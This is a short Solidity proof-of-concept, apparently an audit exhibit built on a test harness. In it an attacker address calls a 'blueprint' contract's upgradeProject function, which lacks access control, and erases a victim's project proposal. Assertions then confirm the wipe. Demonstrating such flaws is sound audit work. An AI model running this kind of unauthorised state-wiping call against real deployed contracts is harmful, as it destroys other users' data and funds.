// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));

        // Victim creates project with proposal request (normal flow)
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "victimProposal", "http://victim");

        (, bytes32 reqBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "victim proposal should exist");

        // Attacker calls upgradeProject (no access control) to wipe victim's project state
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("upgradeProjectNoAuth", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "proposal should be wiped");
    }
}
